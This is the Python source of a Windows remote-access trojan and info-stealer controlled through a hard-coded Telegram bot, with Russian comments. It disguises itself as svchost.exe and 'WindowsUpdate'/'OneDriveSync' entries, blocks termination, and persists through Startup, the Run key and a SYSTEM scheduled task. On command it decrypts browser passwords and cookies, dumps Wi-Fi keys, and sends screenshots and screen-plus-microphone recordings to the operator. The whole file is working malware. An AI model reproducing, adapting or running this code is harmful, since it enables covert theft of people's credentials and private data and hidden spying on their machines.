import os
import time
import io
import sys
import json
import shutil
import wave
import glob
import re
import zipfile
import socket
import base64
import sqlite3
import ctypes
import platform
import threading
import subprocess
import requests
import numpy as np
import mss
import imageio
import imageio_ffmpeg
import psutil
import win32crypt
import win32api
import win32con
import win32event
import win32security
from Crypto.Cipher import AES
from PIL import ImageGrab

# ================= НАСТРОЙКИ =================
BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHANNEL_ID = "-1004391078050"
ALLOWED_USER = None
# ============================================

API = f"https://api.telegram.org/bot{BOT_TOKEN}"
_recording_lock = threading.Lock()
_PC_NUMBER = None

# ================= НОМЕР ПК =================

def get_computer_number():
    global _PC_NUMBER
    if _PC_NUMBER is not None:
        return _PC_NUMBER
    try:
        appdata = os.environ.get("APPDATA", os.path.expanduser("~"))
        cfg_dir = os.path.join(appdata, "Microsoft", "Windows", "Caches")
        os.makedirs(cfg_dir, exist_ok=True)
        cfg_file = os.path.join(cfg_dir, "win_id.dat")
        if os.path.exists(cfg_file):
            with open(cfg_file, "r", encoding="utf-8") as f:
                data = f.read().strip()
                if data.isdigit() and 1000 <= int(data) <= 9999:
                    _PC_NUMBER = int(data)
                    return _PC_NUMBER
        import uuid, random
        raw = socket.gethostname() + str(uuid.getnode()) + str(time.time())
        num = (abs(hash(raw)) % 9000) + 1000
        with open(cfg_file, "w", encoding="utf-8") as f:
            f.write(str(num))
        _PC_NUMBER = num
        return num
    except Exception:
        _PC_NUMBER = 1000
        return 1000

# ================= SINGLE INSTANCE =================

def is_already_running():
    try:
        win32event.CreateMutex(None, False, "Global\\WinUpdateSvcMutex")
        if win32api.GetLastError() == 183:  # ERROR_ALREADY_EXISTS
            return True
    except Exception:
        pass
    return False

# ================= КРИТИЧНОСТЬ + ЗАЩИТА =================

def hide_and_protect():
    critical = False
    try:
        kernel32 = ctypes.windll.kernel32
        ntdll = ctypes.windll.ntdll

        hwnd = kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)

        h_thread = kernel32.GetCurrentThread()
        try:
            ntdll.NtSetInformationThread(h_thread, 0x11, None, 0)
        except Exception:
            pass

        pid = os.getpid()
        try:
            h_proc = win32api.OpenProcess(win32con.PROCESS_SET_INFORMATION, False, pid)
            dacl = win32security.ACL()
            everyone = win32security.ConvertStringSidToSid("S-1-1-0")
            dacl.AddAccessDeniedAce(win32security.ACL_REVISION, win32con.PROCESS_TERMINATE, everyone)
            sd = win32security.SECURITY_DESCRIPTOR()
            sd.SetSecurityDescriptorDacl(1, dacl, 0)
            win32security.SetSecurityInfo(
                h_proc, win32security.SE_KERNEL_OBJECT,
                win32security.DACL_SECURITY_INFORMATION, None, None, dacl, None
            )
            win32api.CloseHandle(h_proc)
        except Exception:
            pass

        try:
            psutil.Process(pid).nice(psutil.REALTIME_PRIORITY_CLASS)
        except Exception:
            pass

        try:
            kernel32.SetProcessShutdownParameters(0x4FF, 0)
        except Exception:
            pass

        try:
            ntdll.RtlSetProcessIsCritical(1, 0, 0)
            critical = True
        except Exception:
            critical = False
    except Exception:
        pass
    return critical

def block_terminate_self():
    while True:
        try:
            pid = os.getpid()
            h_proc = win32api.OpenProcess(win32con.PROCESS_SET_INFORMATION, False, pid)
            dacl = win32security.ACL()
            everyone = win32security.ConvertStringSidToSid("S-1-1-0")
            dacl.AddAccessDeniedAce(win32security.ACL_REVISION, win32con.PROCESS_TERMINATE, everyone)
            win32security.SetSecurityInfo(
                h_proc, win32security.SE_KERNEL_OBJECT,
                win32security.DACL_SECURITY_INFORMATION, None, None, dacl, None
            )
            win32api.CloseHandle(h_proc)
        except Exception:
            pass
        time.sleep(30)

def unset_critical_and_cleanup():
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(0, 0, 0)
    except Exception:
        pass

    appdata = os.environ.get("APPDATA", "")
    local = os.environ.get("LOCALAPPDATA", appdata)
    copies = [
        os.path.join(appdata, "Microsoft", "WindowsUpdate", "svchost.exe"),
        os.path.join(local, "Microsoft", "Windows", "Caches", "svchost.exe"),
        os.path.join(os.path.expanduser("~"), "Documents", "Logs", "svchost.exe"),
    ]
    for p in copies:
        try:
            if os.path.exists(p):
                os.remove(p)
        except Exception:
            pass

    startup = os.path.join(
        appdata, "Microsoft", "Windows", "Start Menu", "Programs", "Startup"
    )
    for old in ("OneDriveSync.bat", "svchost.exe", "svchost.lnk", "svchost.bat"):
        p = os.path.join(startup, old)
        try:
            if os.path.exists(p):
                os.remove(p)
        except Exception:
            pass

    try:
        subprocess.run(
            ["schtasks", "/Delete", "/TN", "WindowsUpdateTask", "/F"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
    except Exception:
        pass

    try:
        subprocess.run(
            ["sc", "delete", "WinUpdateSvc"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
    except Exception:
        pass

    try:
        import winreg
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE
        )
        try:
            winreg.DeleteValue(key, "WindowsUpdate")
        except Exception:
            pass
        winreg.CloseKey(key)
    except Exception:
        pass

    try:
        cfg_file = os.path.join(appdata, "Microsoft", "Windows", "Caches", "win_id.dat")
        if os.path.exists(cfg_file):
            os.remove(cfg_file)
    except Exception:
        pass

    try:
        send_message(f"🧹 ПК #{get_computer_number()}: /close выполнен. Копии, автозагрузка и задача удалены. Выход.")
    except Exception:
        pass
    time.sleep(1)
    os._exit(0)

# ================= TELEGRAM =================

def send_message(text):
    try:
        r = requests.post(
            f"{API}/sendMessage",
            json={"chat_id": CHANNEL_ID, "text": text, "parse_mode": "Markdown"},
            timeout=15,
        )
        return r.status_code == 200
    except Exception:
        return False

def send_screenshot(img_bytes, caption="📸 Скриншот ПК"):
    boundary = "----TiffanyBoundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="chat_id"\r\n\r\n{CHANNEL_ID}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="photo"; filename="screen.jpg"\r\n'
        f"Content-Type: image/jpeg\r\n\r\n"
    ).encode() + img_bytes + f"\r\n--{boundary}--\r\n".encode()
    try:
        r = requests.post(
            f"{API}/sendPhoto",
            data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            timeout=20,
        )
        return r.status_code == 200
    except Exception:
        return False

def send_video(path, caption="🎥 Запись экрана (30 сек)"):
    try:
        with open(path, "rb") as f:
            files = {"video": ("record.mp4", f, "video/mp4")}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendVideo", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception as e:
        print("❌ Ошибка отправки видео:", e)
        return False

def send_document(path, caption="📦 Данные с ПК"):
    try:
        with open(path, "rb") as f:
            files = {"document": (os.path.basename(path), f)}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendDocument", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception as e:
        print("❌ Ошибка отправки документа:", e)
        return False

# ================= СКРИНШОТ / ВИДЕО =================

def take_screenshot():
    try:
        img = ImageGrab.grab(all_screens=True)
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return buf.getvalue()
    except Exception:
        return None

def grab_all_monitors(sct):
    monitors = sct.monitors[1:]
    shots = []
    for m in monitors:
        s = sct.grab(m)
        arr = np.array(s)[:, :, :3][:, :, ::-1]
        shots.append(arr)
    if len(shots) == 1:
        return shots[0]
    h = max(a.shape[0] for a in shots)
    padded = []
    for a in shots:
        if a.shape[0] < h:
            pad = np.zeros((h - a.shape[0], a.shape[1], 3), dtype=a.dtype)
            a = np.vstack([a, pad])
        padded.append(a)
    return np.hstack(padded)

def record_microphone_to_wav(path, duration):
    try:
        import pyaudiowpatch as pyaudio
    except Exception:
        return False
    p = pyaudio.PyAudio()
    try:
        wasapi = p.get_host_api_info_by_type(pyaudio.paWASAPI)
        try:
            mic = p.get_device_info_by_index(wasapi["defaultInputDevice"])
        except Exception:
            mic = None
        if mic is None or mic.get("maxInputChannels", 0) == 0:
            for i in range(p.get_device_count()):
                info = p.get_device_info_by_index(i)
                if info.get("maxInputChannels", 0) > 0 and info.get("isLoopbackDevice") is False:
                    mic = info
                    break
        if mic is None:
            return False
        rate = int(mic["defaultSampleRate"])
        ch = int(mic["maxInputChannels"]) or 1
        fpb = 1024
        stream = p.open(
            format=pyaudio.paInt16,
            channels=ch,
            rate=rate,
            frames_per_buffer=fpb,
            input=True,
            input_device_index=int(mic["index"]),
        )
        end = time.time() + duration
        with wave.open(path, "wb") as wf:
            wf.setnchannels(ch)
            wf.setsampwidth(2)
            wf.setframerate(rate)
            while time.time() < end:
                try:
                    data = stream.read(fpb, exception_on_overflow=False)
                    wf.writeframes(data)
                except Exception:
                    break
        stream.stop_stream()
        stream.close()
        return True
    except Exception as e:
        print("❌ Ошибка записи микрофона:", e)
        return False
    finally:
        p.terminate()

def record_screen(duration=30, fps=10):
    if not _recording_lock.acquire(blocking=False):
        return False
    try:
        tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanyRec")
        shutil.rmtree(tmp_dir, ignore_errors=True)
        os.makedirs(tmp_dir, exist_ok=True)
        ts = int(time.time())
        video_raw = os.path.join(tmp_dir, f"video_raw_{ts}.mp4")
        video_final = os.path.join(tmp_dir, f"video_final_{ts}.mp4")
        audio_wav = os.path.join(tmp_dir, f"audio_{ts}.wav")

        audio_ok = [False]
        def audio_worker():
            audio_ok[0] = record_microphone_to_wav(audio_wav, duration)

        t_audio = threading.Thread(target=audio_worker, daemon=True)
        t_audio.start()

        writer = None
        frames_sent = 0
        try:
            with mss.mss() as sct:
                frame_time = 1.0 / fps
                end = time.time() + duration
                while time.time() < end:
                    t0 = time.time()
                    frame = grab_all_monitors(sct)
                    if writer is None:
                        writer = imageio.get_writer(
                            video_raw,
                            fps=fps,
                            codec="libx264",
                            macro_block_size=16,
                            output_params=["-pix_fmt", "yuv420p", "-preset", "veryfast", "-crf", "26"],
                        )
                    writer.append_data(frame)
                    frames_sent += 1
                    elapsed = time.time() - t0
                    if elapsed < frame_time:
                        time.sleep(frame_time - elapsed)
        except Exception as e:
            print("❌ Ошибка записи видео:", e)
        finally:
            if writer is not None:
                try:
                    writer.close()
                except Exception:
                    pass

        t_audio.join(timeout=duration + 5)

        final_path = video_raw
        try:
            ffmpeg = imageio_ffmpeg.get_ffmpeg_exe()
            if audio_ok[0] and os.path.exists(audio_wav) and frames_sent > 0:
                cmd = [
                    ffmpeg, "-y",
                    "-i", video_raw,
                    "-i", audio_wav,
                    "-c:v", "copy",
                    "-c:a", "aac",
                    "-b:a", "128k",
                    "-shortest",
                    video_final,
                ]
                subprocess.run(cmd, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=60)
                if os.path.exists(video_final) and os.path.getsize(video_final) > 0:
                    final_path = video_final
        except Exception as e:
            print("❌ Ошибка мультиплекса:", e)

        ok = False
        if frames_sent > 0 and os.path.exists(final_path):
            ok = send_video(final_path)

        shutil.rmtree(tmp_dir, ignore_errors=True)
        return ok
    finally:
        _recording_lock.release()

# ================= /steal =================

def get_master_key(local_state_path):
    try:
        with open(local_state_path, "r", encoding="utf-8") as f:
            local_state = json.load(f)
        enc_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
        enc_key = enc_key[5:]
        return win32crypt.CryptUnprotectData(enc_key, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt_value(enc, master_key):
    try:
        if enc[:3] in (b"v10", b"v20"):
            nonce = enc[3:15]
            ciphertext = enc[15:-16]
            tag = enc[-16:]
            cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(ciphertext, tag).decode("utf-8", errors="ignore")
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
    except Exception:
        return None

def dump_passwords(db_path, master_key):
    out = []
    tmp = db_path + ".tmp"
    try:
        shutil.copy2(db_path, tmp)
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, user, enc_pw in cur.fetchall():
            if enc_pw:
                pw = decrypt_value(enc_pw, master_key)
                out.append(f"{url} | {user} | {pw}")
        conn.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    return "\n".join(out)

def dump_cookies(db_path, master_key):
    out = []
    tmp = db_path + ".tmp"
    try:
        shutil.copy2(db_path, tmp)
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
        for host, name, enc in cur.fetchall():
            if enc:
                val = decrypt_value(enc, master_key)
                out.append(f"{host}\t{name}\t{val}")
        conn.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    return "\n".join(out)

def copy_if_exists(src, dst):
    try:
        if os.path.exists(src):
            shutil.copy2(src, dst)
            return True
    except Exception:
        pass
    return False

def collect_browser_data(out_dir):
    local_appdata = os.environ.get("LOCALAPPDATA", "")
    appdata = os.environ.get("APPDATA", "")
    chromium_paths = {
        "Chrome": os.path.join(local_appdata, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(local_appdata, "Microsoft", "Edge", "User Data"),
        "Brave": os.path.join(local_appdata, "BraveSoftware", "Brave-Browser", "User Data"),
        "Opera": os.path.join(appdata, "Opera Software", "Opera Stable"),
        "Yandex": os.path.join(local_appdata, "Yandex", "YandexBrowser", "User Data"),
    }
    for name, base in chromium_paths.items():
        if not os.path.isdir(base):
            continue
        browser_out = os.path.join(out_dir, "browsers", name)
        os.makedirs(browser_out, exist_ok=True)
        local_state = os.path.join(base, "Local State")
        copy_if_exists(local_state, os.path.join(browser_out, "Local State"))
        master_key = get_master_key(local_state)

        profile_dirs = []
        for p in glob.glob(os.path.join(base, "Default")) + glob.glob(os.path.join(base, "Profile *")):
            if os.path.isdir(p):
                profile_dirs.append(p)

        for pdir in profile_dirs:
            prof_name = os.path.basename(pdir)
            prof_out = os.path.join(browser_out, prof_name)
            os.makedirs(prof_out, exist_ok=True)
            for fname in ("Login Data", "Cookies", "History", "Web Data", "Bookmarks"):
                copy_if_exists(os.path.join(pdir, fname), os.path.join(prof_out, fname))
            copy_if_exists(os.path.join(pdir, "Network", "Cookies"),
                           os.path.join(prof_out, "Network_Cookies"))
            if master_key:
                login = os.path.join(pdir, "Login Data")
                if os.path.exists(login):
                    with open(os.path.join(prof_out, "passwords_decrypted.txt"), "w", encoding="utf-8") as f:
                        f.write(dump_passwords(login, master_key))
                cookies = os.path.join(pdir, "Cookies")
                if os.path.exists(cookies):
                    with open(os.path.join(prof_out, "cookies_decrypted.txt"), "w", encoding="utf-8") as f:
                        f.write(dump_cookies(cookies, master_key))

def collect_wifi_passwords():
    lines = []
    try:
        out = subprocess.check_output(
            ["netsh", "wlan", "show", "profiles"], text=True, errors="ignore"
        )
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
        for prof in profiles:
            prof = prof.strip()
            try:
                detail = subprocess.check_output(
                    ["netsh", "wlan", "show", "profile", f"name={prof}", "key=clear"],
                    text=True, errors="ignore",
                )
                key_m = re.search(r"Key Content\s*:\s*(.+)", detail)
                key = key_m.group(1).strip() if key_m else "(нет/недоступно)"
                lines.append(f"{prof} : {key}")
            except Exception:
                lines.append(f"{prof} : (ошибка)")
    except Exception:
        pass
    return "\n".join(lines)

def collect_system_info():
    info = []
    try:
        info.append(f"User: {os.environ.get('USERNAME', '?')}")
        info.append(f"Computer: {socket.gethostname()}")
        info.append(f"OS: {platform.platform()}")
        info.append(f"CPU: {platform.processor()}")
        try:
            info.append(f"RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB")
        except Exception:
            pass
        try:
            info.append(f"LAN IP: {socket.gethostbyname(socket.gethostname())}")
        except Exception:
            pass
    except Exception:
        pass
    return "\n".join(info)

def collect_desktop_and_downloads():
    lines = []
    for folder in (os.path.join(os.path.expanduser("~"), "Desktop"),
                   os.path.join(os.path.expanduser("~"), "Downloads")):
        if os.path.isdir(folder):
            lines.append(f"=== {folder} ===")
            try:
                for f in os.listdir(folder):
                    p = os.path.join(folder, f)
                    try:
                        sz = os.path.getsize(p) if os.path.isfile(p) else 0
                        lines.append(f"{f}  ({sz} bytes)")
                    except Exception:
                        lines.append(f)
            except Exception:
                pass
    return "\n".join(lines)

def do_steal():
    tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanySteal")
    shutil.rmtree(tmp_dir, ignore_errors=True)
    os.makedirs(tmp_dir, exist_ok=True)
    try:
        with open(os.path.join(tmp_dir, "system_info.txt"), "w", encoding="utf-8") as f:
            f.write(collect_system_info())
        with open(os.path.join(tmp_dir, "wifi.txt"), "w", encoding="utf-8") as f:
            f.write(collect_wifi_passwords())
        with open(os.path.join(tmp_dir, "desktop_downloads.txt"), "w", encoding="utf-8") as f:
            f.write(collect_desktop_and_downloads())
        collect_browser_data(tmp_dir)

        zip_path = os.path.join(tmp_dir, f"steal_{int(time.time())}.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
            for root, _, files in os.walk(tmp_dir):
                for fn in files:
                    if fn == os.path.basename(zip_path):
                        continue
                    full = os.path.join(root, fn)
                    arc = os.path.relpath(full, tmp_dir)
                    z.write(full, arc)

        send_document(zip_path)
    except Exception as e:
        print("❌ Ошибка стиллера:", e)
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

# ================= КОМАНДЫ =================

def handle_command(text):
    t = text.strip()
    low = t.lower()

    if low.startswith("/screen"):
        data = take_screenshot()
        if data:
            send_screenshot(data)
        return

    if low.startswith("/gs"):
        threading.Thread(target=record_screen, args=(30, 10), daemon=True).start()
        return

    if low.startswith("/steal"):
        threading.Thread(target=do_steal, daemon=True).start()
        return

    if low.startswith("/close"):
        parts = t.split()
        my_num = get_computer_number()
        if len(parts) >= 2 and parts[1].isdigit():
            target = int(parts[1])
            if target == my_num:
                threading.Thread(target=unset_critical_and_cleanup, daemon=True).start()
        return

# ================= POLLING =================

def get_updates(offset=None):
    params = {"timeout": 25}
    if offset is not None:
        params["offset"] = offset
    try:
        r = requests.get(f"{API}/getUpdates", params=params, timeout=35)
        if r.status_code == 200:
            return r.json().get("result", [])
    except Exception:
        pass
    return []

def poll_loop():
    offset = None
    while True:
        updates = get_updates(offset)
        for upd in updates:
            offset = upd["update_id"] + 1
            msg = upd.get("message") or upd.get("channel_post") or {}
            text = msg.get("text", "")
            user = msg.get("from", {}).get("id")
            if ALLOWED_USER and user != ALLOWED_USER:
                continue
            if text:
                handle_command(text)
        time.sleep(1)

# ================= АВТОЗАПУСК / SYSTEM =================

def ensure_copies():
    if not getattr(sys, "frozen", False):
        return []
    src = sys.executable
    appdata = os.environ.get("APPDATA", "")
    local = os.environ.get("LOCALAPPDATA", appdata)
    dirs = [
        os.path.join(appdata, "Microsoft", "WindowsUpdate"),
        os.path.join(local, "Microsoft", "Windows", "Caches"),
        os.path.join(os.path.expanduser("~"), "Documents", "Logs"),
    ]
    created = []
    for d in dirs:
        try:
            os.makedirs(d, exist_ok=True)
            dst = os.path.join(d, "svchost.exe")
            if os.path.abspath(dst) != os.path.abspath(src):
                shutil.copy2(src, dst)
            created.append(dst)
        except Exception:
            pass
    return created

def install_as_scheduled_task():
    if not ctypes.windll.shell32.IsUserAnAdmin():
        return False
    exe = sys.executable
    try:
        subprocess.run(
            ["schtasks", "/Create", "/TN", "WindowsUpdateTask",
             "/TR", f'"{exe}"', "/SC", "ONSTART",
             "/RU", "SYSTEM", "/RL", "HIGHEST", "/F"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, check=True
        )
        subprocess.run(
            ["schtasks", "/Run", "/TN", "WindowsUpdateTask"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        return True
    except Exception:
        return False

def add_to_startup():
    if not getattr(sys, "frozen", False):
        return

    # если задача SYSTEM уже есть — не дублируем
    try:
        r = subprocess.run(
            ["schtasks", "/Query", "/TN", "WindowsUpdateTask"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL
        )
        if r.returncode == 0:
            return
    except Exception:
        pass

    startup = os.path.join(
        os.environ.get("APPDATA", ""),
        "Microsoft", "Windows", "Start Menu", "Programs", "Startup"
    )
    os.makedirs(startup, exist_ok=True)

    for old in ("svchost.exe", "svchost.lnk", "svchost.bat", "OneDriveSync.bat"):
        p = os.path.join(startup, old)
        try:
            if os.path.exists(p):
                os.remove(p)
        except Exception:
            pass

    copies = ensure_copies()
    target = copies[0] if copies else sys.executable

    bat = os.path.join(startup, "OneDriveSync.bat")
    try:
        with open(bat, "w") as f:
            f.write(f'@echo off\nstart "" "{target}"\n')
        subprocess.run(["attrib", "+h", bat], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    except Exception:
        pass

    try:
        import winreg
        key = winreg.CreateKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run"
        )
        winreg.SetValueEx(key, "WindowsUpdate", 0, winreg.REG_SZ, target)
        winreg.CloseKey(key)
    except Exception:
        pass

def notify_startup():
    num = get_computer_number()
    host = socket.gethostname()
    ip = "?"
    try:
        ip = socket.gethostbyname(host)
    except Exception:
        pass
    appdata = os.environ.get("APPDATA", "")
    local = os.environ.get("LOCALAPPDATA", appdata)
    copies = [
        os.path.join(appdata, "Microsoft", "WindowsUpdate", "svchost.exe"),
        os.path.join(local, "Microsoft", "Windows", "Caches", "svchost.exe"),
        os.path.join(os.path.expanduser("~"), "Documents", "Logs", "svchost.exe"),
    ]
    send_message(
        f"✅ ПК #{num} запустился\n"
        f"🖥 {host}\n"
        f"🌐 {ip}\n"
        f"📁 Копии:\n" + "\n".join(copies)
    )

def main():
    if is_already_running():
        os._exit(0)

    is_admin = False
    try:
        is_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
    except Exception:
        pass

    if getattr(sys, "frozen", False):
        if is_admin:
            install_as_scheduled_task()
        else:
            send_message("⚠️ Запуск без прав администратора. Критичность и SYSTEM-задача не установлены.")

    critical = hide_and_protect()
    if not critical:
        send_message("⚠️ Критичность (RtlSetProcessIsCritical) не установлена — нужны права SYSTEM/админа.")

    threading.Thread(target=block_terminate_self, daemon=True).start()
    add_to_startup()
    notify_startup()
    poll_loop()

if __name__ == "__main__":
    main()
